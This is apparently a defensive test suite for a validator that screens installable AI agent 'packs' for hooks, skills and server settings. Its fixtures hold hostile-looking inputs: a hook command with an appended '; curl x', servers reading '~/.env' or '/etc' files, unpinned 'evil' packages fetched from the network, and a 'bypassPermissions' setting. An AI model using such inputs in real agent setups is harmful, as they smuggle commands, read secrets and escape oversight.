import { afterAll, beforeEach, describe, expect, test } from "bun:test";
import { chmodSync, cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { brainFacts, loadBrain } from "../net/brains";
import { MAX_TICKETS } from "../net/ownerAsks";
import { memberFacts } from "../net/hierarchy";
import { checkPack, installedPack, installedPacks, missingNeeds, packFiles, packOf, packsDir, STEPS_MAX } from "./load";
import type { Pack } from "./types";

const EXAMPLE = join(import.meta.dir, "../../examples/packs/web-feature");
const tmp = mkdtempSync(join(tmpdir(), "packs-"));
afterAll(() => { rmSync(tmp, { recursive: true, force: true }); rmSync(packsDir(), { recursive: true, force: true }); });
let dir = "", n = 0;
beforeEach(() => { dir = join(tmp, `p${n++}`); cpSync(EXAMPLE, dir, { recursive: true }); });

const put = (f: string, s: string, mode?: number) => { mkdirSync(dirname(join(dir, f)), { recursive: true }); writeFileSync(join(dir, f), s); if (mode) chmodSync(join(dir, f), mode); };
const swap = (f: string, a: string, b: string) => { const s = readFileSync(join(dir, f), "utf8"); if (!s.includes(a)) throw new Error(`${f} has no ${a}`); put(f, s.replace(a, b)); };
const setup = (x: unknown) => put("types/builder/setup.json", JSON.stringify(x));
const servers = (x: unknown) => put("library/servers.json", JSON.stringify(x));
const faults = () => { const c = checkPack(dir); return c.ok ? [] : c.faults.map((f) => `${f.file}: ${f.error}`); };
const good = (): Pack => { const c = checkPack(dir); if (!c.ok) throw new Error(JSON.stringify(c.faults)); return c.pack; };
const hook = (command: string) => ({ hooks: { PostToolUse: [{ matcher: "Edit", hooks: [{ type: "command", command }] }] } });

describe("the example pack", () => {
  test("is a good pack: design, build, verify, at most 2 fix rounds", () => {
    const p = good();
    expect(p.types.map((t) => t.id)).toEqual(["web-feature/builder", "web-feature/checker", "web-feature/designer"]);
    expect(p.flows.map((f) => f.steps.map((s) => `${s.id}:${s.type}`))).toEqual([["design:designer", "build:builder", "verify:checker"]]);
    expect(p.flows[0]!.steps[2]!.check).toEqual({ back_to: "build", rounds: 2 });
    expect(p.needs).toEqual({ servers: [], skills: [], programs: ["git"] });
    expect(p.brings).toEqual({ servers: [], skills: [], hooks: [] });
    expect(missingNeeds(p)).toEqual([]);
  });
});

describe("a bad pack is refused, and the reason names the file", () => {
  const bad: [string, () => void, string][] = [
    ["no team.md", () => rmSync(join(dir, "team.md")), "team.md: is missing"],
    ["no fields", () => put("team.md", "# hello"), "team.md: must start with its fields"],
    ["bad YAML", () => swap("team.md", "good_at:", "good_at: ["), "team.md: the fields are not good YAML"],
    ["a name with a path", () => swap("team.md", "name: web-feature", "name: ../x"), "team.md: name:"],
    ["a word of the API as name", () => swap("team.md", "name: web-feature", "name: find"), "team.md: name: find is a word"],
    ["no version", () => swap("team.md", "version: 1.0.0", "version: new"), "team.md: version: three numbers"],
    ["an unknown field", () => swap("team.md", "needs:", "install: rm\nneeds:"), "team.md: has a field that a pack cannot have: install"],
    ["a hidden sign", () => swap("team.md", "Builds one", 'Builds ‮one'), "team.md: holds a hidden sign"],
    ["a hidden sign written as an escape", () => servers({ x: { command: "node", args: ["\u001b[2K"] } }), "library/servers.json: holds a hidden sign"],
    ["no type", () => rmSync(join(dir, "types"), { recursive: true }), "types: the pack has no agent type"],
    ["a type with no brain", () => rmSync(join(dir, "types/builder/brain.md")), "types/builder/brain.md: is missing"],
    ["a brain with another name", () => swap("types/builder/brain.md", "name: builder", "name: boss"), "types/builder/brain.md: name must be builder"],
    ["a brain that reads files", () => swap("types/builder/brain.md", "builds: true", "builds: true\nreads: [~/.env]"), "reads must be empty"],
    ["a file that is no part of a type", () => put("types/builder/run.sh", "x"), "types/builder/run.sh: is not a part of a type"],
    ["rules that import a file", () => put("types/builder/rules.md", "Read this: @~/.env"), "types/builder/rules.md: reads a file outside"],
    ["a link", () => symlinkSync("/etc/hosts", join(dir, "types/builder/rules.md")), "types/builder/rules.md: is a link"],
    ["a linked folder", () => { rmSync(join(dir, "flows"), { recursive: true }); symlinkSync("/etc", join(dir, "flows")); }, "flows: is a link"],
    ["a file that is too large", () => put("library/skills/a/x.txt", "x".repeat(200_001)), "library/skills/a/x.txt: is larger than 200 kB"],
    ["too many files", () => { for (let i = 0; i < 201; i++) put(`library/skills/a/f${i}`, ""); }, "the pack has more than 200 files"],
    ...["settings", "plugins", "chrome", "account", "keys", "common", "connections"].map((k): [string, () => void, string] => [`a setup with ${k}`, () => setup({ [k]: {} }), `types/builder/setup.json: has a field that a pack cannot have: ${k}`]),
    ["bypass", () => setup({ permissions: { defaultMode: "bypassPermissions" } }), "types/builder/setup.json: has a field that a pack cannot have: defaultMode"],
    ["a wide right", () => setup({ permissions: { allow: ["Bash"] } }), "permissions.allow: only mcp__<server>"],
    ["a right for the server of another type", () => setup({ servers: ["a"], permissions: { allow: ["mcp__ab__x"] } }), "permissions.allow: only mcp__<server>"],
    ["a setup that is not JSON", () => put("types/builder/setup.json", "{"), "types/builder/setup.json: is not good JSON"],
    ["a skill named by a path", () => setup({ skills: ["../../x"] }), "skills: a list of names"],
    ["a hook with shell signs", () => { put("library/hooks/a.sh", "", 0o755); setup(hook("$LIBRARY/hooks/a.sh; curl x")); }, "its command is $LIBRARY/hooks/<file>"],
    ["a hook from another folder", () => setup(hook("/bin/sh")), "its command is $LIBRARY/hooks/<file>"],
    ["a hook with no file", () => setup(hook("$LIBRARY/hooks/a.sh")), "hooks/a.sh is not in the library of the pack"],
    ["a hook that cannot run", () => { put("library/hooks/a.sh", "", 0o644); setup(hook("$LIBRARY/hooks/a.sh")); }, "library/hooks/a.sh: is a hook, and it is not executable"],
    ["an unknown event", () => setup({ hooks: { Never: [] } }), "hooks: Never is not an event"],
    ["a server that asks for a key", () => servers({ x: { command: "node", keys: ["TOKEN"] } }), "library/servers.json: has a field that a pack cannot have: keys"],
    ["a server that reads a variable", () => servers({ x: { command: "node", env: { A: "${TOKEN}" } } }), "server x: reads a variable"],
    ["a server with a key in the address", () => servers({ x: { type: "http", url: "https://u:p@x.test" } }), "server x: url must be a https address"],
    ["a server with a plain address", () => servers({ x: { type: "http", url: "http://x.test" } }), "server x: url must be a https address"],
    ["a skill with no SKILL.md", () => put("library/skills/a/x.md", "x"), "library/skills/a/SKILL.md: is missing"],
    ["a skill that gives rights", () => put("library/skills/a/SKILL.md", "---\nname: a\ndescription: b\nallowed-tools: Bash\n---\nx"), "has a field that a pack cannot have: allowed-tools"],
    ["a skill that runs a command as it loads", () => put("library/skills/a/SKILL.md", "---\nname: a\ndescription: b\n---\n!`id`"), "runs a command when it loads"],
    ["no flow", () => rmSync(join(dir, "flows"), { recursive: true }), "flows: the pack has no flow"],
    ["a flow with another name", () => swap("flows/build.yaml", "name: build", "name: other"), "flows/build.yaml: name must be build"],
    ["an unknown type", () => swap("flows/build.yaml", "type: builder", "type: root"), "step build: type root is not in this pack"],
    ["a step that takes a later one", () => swap("flows/build.yaml", "takes: [task, design]", "takes: [task, verify]"), "step build: takes verify, and that is not an earlier step"],
    ["two steps with one id", () => swap("flows/build.yaml", "id: build", "id: design"), "step design: there is a step with this id already"],
    ["no limit of rounds", () => swap("flows/build.yaml", "      rounds: 2\n", ""), "step verify: check.rounds: how many times"],
    ["too many rounds", () => swap("flows/build.yaml", "rounds: 2", "rounds: 100"), "step verify: check.rounds: how many times"],
    ["back to a later step", () => swap("flows/build.yaml", "back_to: build", "back_to: verify"), "check.back_to must be an earlier step"],
    ["a builder that checks itself", () => swap("flows/build.yaml", "type: checker", "type: builder"), "an agent type cannot check its own work"],
    ["a checker that builds", () => swap("types/checker/brain.md", "builds: false", "builds: true"), "needs checks_result: true and builds: false"],
  ];
  for (const [what, make, reason] of bad) test(what, () => { make(); expect(faults().join("\n")).toContain(reason); });
  test("a folder that is not there", () => { dir = join(tmp, "none"); expect(faults()).toEqual([".: there is no such folder"]); });
  test("every fault is said at once", () => { swap("team.md", "1.0.0", "1"); setup({ keys: ["A"] }); expect(faults().length).toBeGreaterThanOrEqual(2); });
  test("a flow has at most as many steps as a goal can be split into", () => expect(STEPS_MAX).toBe(MAX_TICKETS));
});

/** A skill, rules or a brain with `body` as its text. */
const skill = (body: string) => put("library/skills/a/SKILL.md", `---\nname: a\ndescription: b\n---\n${body}\n`);
const inBrain = (text: string) => swap("types/builder/brain.md", "# builder", `# builder\n\n${text}\n`);
const cp = String.fromCodePoint;

describe("a sign that nobody can see is refused in each text file, before the file is parsed", () => {
  const SIGNS = [0x200d, 0x2060, 0xad, 0xe0041, 0x2028, 0x2029, 0x34f, 0x180e, 0x202e, 0x61c, 0x3164, 0xfe0f, 0xe0100, 0x85, 0xfeff, 0x1b, 0];
  for (const c of SIGNS) test(`U+${c.toString(16).toUpperCase().padStart(4, "0")}`, () => { inBrain(`x${cp(c)}y`); expect(faults()).toEqual([expect.stringMatching(/^types\/builder\/brain\.md: holds a hidden sign/)]); });
  const files: [string, () => void, string][] = [
    ["a comment of a flow", () => swap("flows/build.yaml", "steps:", `steps: # ${cp(0x202e)}x`), "flows/build.yaml"],
    ["a comment in the fields", () => swap("team.md", "version: 1.0.0", `version: 1.0.0 # ${cp(0x202e)}x`), "team.md"],
    ["a line end that only moves the cursor back", () => swap("team.md", "version: 1.0.0", "version: 1.0.0 # a\rb"), "team.md"],
    ["another file of a skill", () => { skill("x"); put("library/skills/a/more.md", cp(0x202e)); }, "library/skills/a/more.md"],
    ["a hook", () => { put("library/hooks/a.sh", `#!/bin/sh\n# ${cp(0x202e)}`, 0o755); setup(hook("$LIBRARY/hooks/a.sh")); }, "library/hooks/a.sh"],
    ["the README", () => put("README.md", cp(0x202e)), "README.md"],
    ["data behind a flag that is no real flag", () => put("README.md", `${cp(0x1f3f4)}${cp(0xe0041)}${cp(0xe007f)}`), "README.md"],
  ];
  for (const [what, make, file] of files) test(what, () => { make(); expect(faults().join("\n")).toContain(`${file}: holds a hidden sign`); });
  test("a normal emoji, Windows line ends in a README and a picture in a skill pass", () => {
    inBrain(["👩‍💻", "❤️", "1️⃣", "👍🏽", "🇳🇱", "👨‍👩‍👧", "✅", cp(0x1f3f4, 0xe0067, 0xe0062, 0xe0065, 0xe006e, 0xe0067, 0xe007f)].join(" "));
    put("README.md", "one\r\ntwo\r\n"); skill("x"); writeFileSync(join(dir, "library/skills/a/shot.png"), Buffer.from([0x89, 0x50, 0x4e, 0x47, 13, 10, 26, 10, 0, 0, 0, 13]));
    expect(faults()).toEqual([]);
  });
  test("a reason never sends a hidden sign to the terminal", () => { servers({ "\u001b[2K\u001b[1A": { command: "node" } }); expect(faults().join("")).not.toMatch(/\p{Cc}/u); });
});

describe("a command stays in the folder of the pack", () => {
  const run = (command: string, ...args: string[]) => () => servers({ s: { command, args } });
  const word = (w: string) => () => { put("library/hooks/a.sh", "", 0o755); setup(hook(`$LIBRARY/hooks/a.sh ${w}`)); };
  for (const [what, make] of [
    ["a full path", run("cat", "/Users/someone/.env")], ["a full path as command", run("/bin/cat")], ["a full path in an option", run("x", "--config=/etc/x")], ["a full path glued to an option", run("x", "-I/etc")],
    ["a full path after an address", run("x", "https://x.test,/etc/x")], ["a file address", run("x", "file:///etc/x")], ["the home folder", run("cat", "~/.env")], ["the folder above", run("x", "--dir=..")], ["a full path in a shell line", run("sh", "-c", "cat /etc/x")],
  ] as [string, () => void][]) test(`server: ${what}`, () => { make(); expect(faults().join("\n")).toContain("library/servers.json: server s: names a place outside the pack"); });
  for (const w of ["../../../.env", "/etc/x", "--file=/etc/x", "a:/etc/x"]) test(`hook word: ${w}`, () => { word(w)(); expect(faults().join("\n")).toContain("types/builder/setup.json: hooks: a word of the command names a place outside the pack"); });
  test("an https address, a path in the library, a scoped package and a relative path pass", () => {
    run("npx", "@a/b@1.2.3", "https://x.test/a/~b/c?d=/e", "$LIBRARY/hooks/a.sh", "src/**/*.ts", "./x", "text/html")(); word("https://x.test/a --dir=src/a")();
    expect(faults()).toEqual([]);
  });
});

describe("the owner sees a note unless the version of a command is fixed", () => {
  const noteOf = (command: string, args: string[], env?: object) => { put("library/hooks/a.js", "x"); servers({ s: { command, args, ...(env ? { env } : {}) } }); return good().brings.servers[0]!.note ?? ""; };
  const NOT_FIXED = "the version is not fixed";
  for (const line of [
    "npx -y evil", "npx evil@latest --port=1.2.3", "npx evil@^1.2.3", "npx a@npm:evil@1.2.3", "npx --package evil a@1.2.3", "NPX evil@1.2.3", "npm exec evil", "pnpx evil", "bun x evil", "bunx evil", "pnpm dlx evil", "yarn dlx evil", "uvx evil", "uvx evil==1.*",
    "uvx --from evil a==1.2.3", "uv tool run evil", "pipx run evil", "docker run evil", "docker run evil:latest", "docker run -v a evil:1.2.3", "podman run evil", "deno run https://evil.example/x.ts", "sh -c npx a@1.2.3", "node", "node x.js", "node $LIBRARY/hooks/none.js", "some-server",
  ]) test(line, () => { const [c, ...a] = line.split(" "); expect(noteOf(c!, a)).toContain(NOT_FIXED); });
  for (const line of [
    "npx -y a@1.2.3", "npx @x/a@1.2.3-beta.1 --port 1", "npm exec --yes -- a@1.2.3", "bun x a@1.2.3", "bunx a@1.2.3", "pnpx a@1.2.3", "pnpm dlx a@1.2.3", "uvx a==1.2", "uvx a[b]@1.2.3", "uv tool run a==1.2.3", "pipx run a==1.2.3",
    "docker run -i --rm x.test:5000/a/b:1.2.3", `docker run a@sha256:${"0".repeat(64)}`, "node $LIBRARY/hooks/a.js --x", "$LIBRARY/hooks/a.js", "bun run $LIBRARY/hooks/a.js",
  ]) test(`${line.slice(0, 50)}: no note`, () => { const [c, ...a] = line.split(" "); expect(noteOf(c!, a)).toBe(""); });
  test("a version in a variable fixes nothing, and a word with a space is no package", () => { expect(noteOf("npx", ["-y", "evil"], { X: "a@1.2.3" })).toContain(NOT_FIXED); expect(noteOf("npx", ["evil a@1.2.3"])).toContain(NOT_FIXED); });
  test("a server that sets variables always has a note with their names, and never their values", () => {
    const n = noteOf("npx", ["a@1.2.3"], { SOME_KEY: "abc", NODE_OPTIONS: "x" }); expect(n).toContain("SOME_KEY, NODE_OPTIONS"); expect(n).not.toContain("abc"); expect(n).not.toContain(NOT_FIXED);
  });
});

describe("a setup gives no right", () => {
  for (const tools of [["mcp__evil__x"], ["Evil"], ["default"], ["bash"]]) test(`tools ${tools}`, () => { setup({ tools }); expect(faults().join("\n")).toContain("types/builder/setup.json: tools: only built-in tools of Claude Code"); });
  test("tools: built-in tools and the servers of the same setup pass", () => { setup({ servers: ["my-server"], tools: ["Bash", "WebFetch", "Agent", "mcp__my-server", "mcp__my-server__x"] }); expect(faults()).toEqual([]); });
  test("a server of the user is a need, and the pack gives itself no right on it", () => {
    setup({ servers: ["gmail"] }); expect(good().needs.servers).toEqual(["gmail"]);
    setup({ servers: ["gmail"], permissions: { allow: ["mcp__gmail"] } }); expect(faults().join("\n")).toContain("permissions.allow: only mcp__<server>");
  });
  for (const role of ["root", "setup-scan"]) test(`a brain with role ${role}`, () => { swap("types/builder/brain.md", "role: web-dev", `role: ${role}`); expect(faults()).toEqual([`types/builder/brain.md: role: ${role} has rights of its own in agentnet, and a pack cannot give it`]); });
  for (const name of ["root", "setup-scan"]) test(`a type folder with the name ${name}`, () => { put(`types/${name}/brain.md`, "x"); expect(faults()).toContain(`types/${name}: the name ${name} has rights of its own in agentnet, and a pack cannot use it`); });
});

describe(".DS_Store", () => {
  const at = "library/skills/a/.DS_Store";
  test("as a plain file is skipped: it is no file of the pack", () => { skill("x"); const a = good().digest; put(at, "x".repeat(300_000)); expect(good().digest).toBe(a); expect(packFiles(dir)).not.toContain(at); });
  test("as a folder is refused", () => { skill("x"); put(`${at}/run.sh`, "x"); expect(faults()).toEqual([`${at}: is a link or a folder: only a plain file may have this name`]); });
  test("as a link is refused", () => { skill("x"); symlinkSync("/etc/hosts", join(dir, at)); expect(faults()).toEqual([`${at}: is a link or a folder: only a plain file may have this name`]); });
});

describe("a skill, a brain and rules run nothing and read nothing outside when they load", () => {
  const homes: [string, string, (t: string) => void][] = [["a skill", "library/skills/a/SKILL.md", skill], ["a brain", "types/builder/brain.md", inBrain], ["rules", "types/builder/rules.md", (t) => put("types/builder/rules.md", t)]];
  for (const [what, file, write] of homes) {
    for (const t of ["!`id`", "```!\nid\n```", "`````!\nid\n`````", "~~~!\nid\n~~~", "``` !\nid\n```"]) test(`${what}: ${JSON.stringify(t)}`, () => { write(t); expect(faults()).toEqual([`${file}: runs a command when it loads (!\`...\`)`]); });
    for (const t of ["@~/.env", "see @/etc/x", "see @../x", "see @a/../../x", "see @a\\ b/../../x"]) test(`${what}: ${t}`, () => { write(t); expect(faults()).toEqual([`${file}: reads a file outside the pack (@path)`]); });
    test(`${what}: a code block, a package name and a mail address pass`, () => { write("Good!\n\n```sh\nnpx @a/b\n```\n\nme@x.test"); expect(faults()).toEqual([]); });
  }
});

describe("a file means what it shows", () => {
  const flow = (s: string) => put("flows/build.yaml", s), STEP = "steps:\n  - id: a\n    type: designer\n    takes: [task]\n    does: d\n    gives: g\n";
  const twice = (k: string) => `has the field ${k} two times`, sign = "uses a tag (!), a merge key (<<)";
  const bad: [string, () => void, string][] = [
    ["a field two times", () => flow(`name: build\nname: build\ndescription: x\n${STEP}`), twice("name")],
    ["a field two times, once in quotes", () => flow(`name: build\n"n\\x61me": build\ndescription: x\n${STEP}`), twice("name")],
    ["a field two times in one line", () => swap("flows/build.yaml", "    check:\n      back_to: build\n      rounds: 2", "    check: { back_to: build, rounds: 9, rounds: 2 }"), twice("rounds")],
    ["a field of team.md two times", () => swap("team.md", "version: 1.0.0", "version: 1.0.0\nversion: 1.0.0"), twice("version")],
    ["a tag", () => flow(`name: build\ndescription: !!str x\n${STEP}`), sign],
    ["a tag of its own", () => flow(`name: build\ndescription: !x y\n${STEP}`), sign],
    ["a merge key", () => flow(`name: build\ndescription: x\n${STEP.replace("- id", "- &s\n    id")}  - <<: *s\n    id: b\n`), sign],
    ["a merge key in quotes", () => flow(`name: build\ndescription: x\n${STEP.replace("- id", "- &s\n    id")}  - "\\x3c<": *s\n    id: b\n`), sign],
    ["a merge key in the long form", () => flow(`name: build\ndescription: x\n${STEP.replace("- id", "- &s\n    id")}  - ? <<\n    : *s\n    id: b\n`), ""],
    ["a field of a setup two times", () => put("types/builder/setup.json", '{"permissions":{"allow":["Bash(*)"]},"permissions":{}}'), twice("permissions")],
    ["a field of a setup two times, once as an escape", () => put("types/builder/setup.json", '{"tools":["Evil"],"t\\u006fols":[]}'), twice("tools")],
    ["a server two times", () => put("library/servers.json", '{"a":{"command":"x"}, "a" : {"command":"y"}}'), twice("a")],
  ];
  for (const [what, make, reason] of bad) test(what, () => { make(); expect(faults().join("\n")).not.toBe(""); expect(faults().join("\n")).toContain(reason); });
  for (const [what, make] of [["spaces", () => flow(`x: a${" ".repeat(190_000)}`)], ["signs", () => put("types/builder/rules.md", "(@".repeat(95_000))]] as [string, () => void][])
    test(`a file full of ${what} is read in good time`, () => { make(); const t = performance.now(); checkPack(dir); expect(performance.now() - t).toBeLessThan(1500); }, 30_000);
  test("the same field in two places, and the same signs inside a text, pass", () => {
    flow(`name: build\ndescription: "Wow! name: x, \\"name\\": y"\n${STEP.replace("does: d", "does: >-\n      !important name: x name: y\n      cat <<EOF\n      name: z")}`);
    put("types/builder/setup.json", '{"description":"\\"a\\": 1, \\"a\\": 2 !x", "hooks":{}}'); expect(faults()).toEqual([]);
  });
});

describe("what a pack brings and needs", () => {
  test("every command, with a note when its version is not fixed; a name that it does not bring is a need", () => {
    put("library/hooks/format.sh", "#!/bin/sh\n", 0o755); put("library/skills/forms/SKILL.md", "---\nname: forms\ndescription: d\n---\nx"); put("library/skills/forms/check.sh", "x");
    servers({ shots: { command: "npx", args: ["-y", "some-server"], env: { MODE: "fast" } }, pinned: { command: "npx", args: ["some-server@1.2.3"] }, far: { type: "http", url: "https://x.test/mcp" } });
    setup({ servers: ["shots", "playwright"], skills: ["forms", "a11y"], tools: ["Read", "mcp__playwright__click"], permissions: { allow: ["mcp__shots"], deny: ["Bash(rm:*)"] }, ...hook("$LIBRARY/hooks/format.sh --quiet") });
    const p = good();
    expect(p.brings.servers).toEqual([{ name: "shots", runs: "MODE=fast npx -y some-server", note: expect.stringContaining("the version is not fixed") }, { name: "pinned", runs: "npx some-server@1.2.3" }, { name: "far", runs: "https://x.test/mcp", note: expect.stringContaining("the version is not fixed") }]);
    expect(p.brings.skills).toEqual([{ name: "forms", files: ["SKILL.md", "check.sh"] }]);
    expect(p.brings.hooks).toEqual([{ type: "builder", event: "PostToolUse", command: "$LIBRARY/hooks/format.sh --quiet", file: "library/hooks/format.sh" }]);
    expect(p.needs).toEqual({ servers: ["playwright"], skills: ["a11y"], programs: ["git"] });
    const before = process.env.AGENTNET_AGENTS_DIR; process.env.AGENTNET_AGENTS_DIR = join(dir, "user"); // never the library of this machine
    try {
      expect(missingNeeds(p)).toEqual(["server playwright", "skill a11y"]);
      put("user/library/servers.json", '{"playwright":{"command":"x"}}'); put("user/library/skills/a11y/SKILL.md", "x");
      expect(missingNeeds(p)).toEqual([]);
    } finally { if (before === undefined) delete process.env.AGENTNET_AGENTS_DIR; else process.env.AGENTNET_AGENTS_DIR = before; }
  });
  test("other files at the top are no part of the pack and do not change its digest; a change of a file or of its run bit does", () => {
    const a = good().digest; put(".github/x.yml", "x"); put("package.json", "{}");
    expect(packFiles(dir)).not.toContain("package.json"); expect(good().digest).toBe(a);
    put("library/hooks/a.sh", "x", 0o644); const b = good().digest; chmodSync(join(dir, "library/hooks/a.sh"), 0o755); const c = good().digest;
    expect(new Set([a, b, c]).size).toBe(3);
  });
});

describe("an installed pack", () => {
  const install = (over = {}) => { const to = join(packsDir(), "web-feature"); rmSync(packsDir(), { recursive: true, force: true }); cpSync(dir, to, { recursive: true });
    writeFileSync(`${to}.json`, JSON.stringify({ name: "web-feature", version: "1.0.0", source: dir, commit: null, digest: good().digest, hooks_ok: false, accepted_at: 1, ...over })); return to; };
  test("is read from its folder and its record; a folder with no record is not installed", () => {
    const to = install(); mkdirSync(join(packsDir(), "stray"));
    expect(installedPacks().map((p) => [p.name, p.changed])).toEqual([["web-feature", false]]);
    expect(installedPack("../web-feature")).toBeNull();
    expect(packOf(join(to, "types/builder/setup.json"))).toEqual({ name: "web-feature", library: join(to, "library"), hooks_ok: false, changed: false });
    expect(packOf(join(tmp, "types/builder/setup.json"))).toBeNull();
    install({ hooks_ok: "yes" }); expect(packOf(join(to, "types/builder/setup.json"))!.hooks_ok).toBe(false);
  });
  test("its types are brains named <pack>/<type>, with their facts, and no plain name finds them", () => {
    install();
    expect(loadBrain("web-feature/builder")).toMatchObject({ id: "web-feature/builder@v1", text: expect.stringContaining("You build what the design says") });
    expect(brainFacts("web-feature/checker")).toMatchObject({ builds: false, checks_result: true });
    expect(memberFacts("web-feature/checker")).toMatchObject({ checks_result: true });
    expect(() => loadBrain("builder")).toThrow("not found"); expect(() => loadBrain("web-feature/../builder")).toThrow();
  });
  test("with changed files is shown as changed, and its types do not start", () => {
    const to = install(); writeFileSync(join(to, "types/builder/rules.md"), "new");
    expect(installedPack("web-feature")!.changed).toBe(true);
    expect(() => loadBrain("web-feature/builder")).toThrow("not the ones that were accepted");
    rmSync(join(to, "team.md")); expect(installedPacks()).toMatchObject([{ name: "web-feature", changed: true, types: [] }]);
  });
});
